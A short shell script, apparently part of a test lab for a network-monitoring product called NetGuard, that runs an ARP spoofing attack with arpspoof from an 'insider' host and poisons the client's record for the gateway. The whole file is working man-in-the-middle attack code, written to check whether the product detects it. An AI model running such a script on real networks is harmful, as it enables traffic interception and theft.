#!/bin/sh
# ARP spoofing (MUST). Runs in ng-insider (172.16.0.20), same LAN as the client.
# Tells the client "172.16.0.1 (the gateway) is at <insider MAC>". Usage: arpspoof.sh [seconds]
SECS=${1:-10}
# announce our real address first (as any PC does), so NetGuard can name the attacker's IP
ping -c 1 -W 1 172.16.0.10 >/dev/null 2>&1
exec timeout "$SECS" arpspoof -i eth0 -t 172.16.0.10 172.16.0.1
